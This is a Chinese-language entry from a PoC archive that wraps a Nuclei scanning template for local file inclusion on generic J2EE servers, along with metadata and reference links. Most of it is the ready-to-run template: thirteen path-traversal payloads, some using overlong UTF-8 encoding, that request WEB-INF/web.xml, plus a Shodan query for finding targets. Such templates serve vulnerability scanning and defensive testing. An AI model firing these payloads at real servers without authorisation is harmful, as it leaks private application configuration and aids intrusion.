---
title: 'generic-j2ee-lfi: Generic J2EE LFI Scan Panel - Detect'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Generic J2EE
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-j2ee-lfi.yaml
biupoc_url: https://poc.biu.life/ti/cgzKsLaFNgYy7OTzjc90kFVaIqj0aPtF93sSfyBjEhDrihfDiB1XbPPZ2v8Z3aWRvwHDY2BPl38DT0-IvzZimJYwhi--OhGexTk
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-j2ee-lfi.yaml
- https://s4e.io/tools/j2ee-lfi-vulnerability-scanner
- https://github.com/JoshMorrison99/url-based-nuclei-templates/blob/main/lfi-j2ee.yaml
- https://github.com/portswigger/j2ee-scan
- https://github.com/netsec/j2ee-scan
---

# generic-j2ee-lfi: Generic J2EE LFI Scan Panel - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cgzKsLaFNgYy7OTzjc90kFVaIqj0aPtF93sSfyBjEhDrihfDiB1XbPPZ2v8Z3aWRvwHDY2BPl38DT0-IvzZimJYwhi--OhGexTk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Generic J2EE
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Generic J2EE Scan panel was detected. Looks for J2EE specific LFI vulnerabilities; tries to leak the web.xml file.

## PoC

```yaml
id: generic-j2ee-lfi

info:
  name: Generic J2EE LFI Scan Panel - Detect
  author: davidfegyver
  severity: high
  description: Generic J2EE Scan panel was detected. Looks for J2EE specific LFI vulnerabilities; tries to leak the web.xml file.
  reference:
    - https://github.com/ilmila/J2EEScan/blob/master/src/main/java/burp/j2ee/issues/impl/LFIModule.java
    - https://gist.github.com/harisec/519dc6b45c6b594908c37d9ac19edbc3
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 13
    shodan-query: http.title:"J2EE"
  tags: lfi,generic,j2ee,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"
    payloads:
      paths:
        - "/../../../../WEB-INF/web.xml"
        - "/../../../WEB-INF/web.xml"
        - "/../../WEB-INF/web.xml"
        - "/%c0%ae/%c0%ae/WEB-INF/web.xml"
        - "/%c0%ae/%c0%ae/%c0%ae/WEB-INF/web.xml"
        - "/%c0%ae/%c0%ae/%c0%ae/%c0%ae/WEB-INF/web.xml"
        - "/../../../WEB-INF/web.xml;x="
        - "/../../WEB-INF/web.xml;x="
        - "/../WEB-INF/web.xml;x="
        - "/WEB-INF/web.xml"
        - "/.//WEB-INF/web.xml"
        - "/../WEB-INF/web.xml"
        - "/%c0%ae/WEB-INF/web.xml"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<servlet-name>"
          - "</web-app>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210084df97c31856cab8157eea242482fd78c82c95e8877313aea8198b70bef5f52802203ec36471693b7ccb85323e4758d0a2da2c662816d651366c890e2f655cc9d50c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_generic-j2ee-lfi-generic-j2ee-lfi-scan-panel-detect.yaml`](../../pocs/2025/2025_generic-j2ee-lfi-generic-j2ee-lfi-scan-panel-detect.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-j2ee-lfi.yaml
- https://s4e.io/tools/j2ee-lfi-vulnerability-scanner
- https://github.com/JoshMorrison99/url-based-nuclei-templates/blob/main/lfi-j2ee.yaml
- https://github.com/portswigger/j2ee-scan
- https://github.com/netsec/j2ee-scan
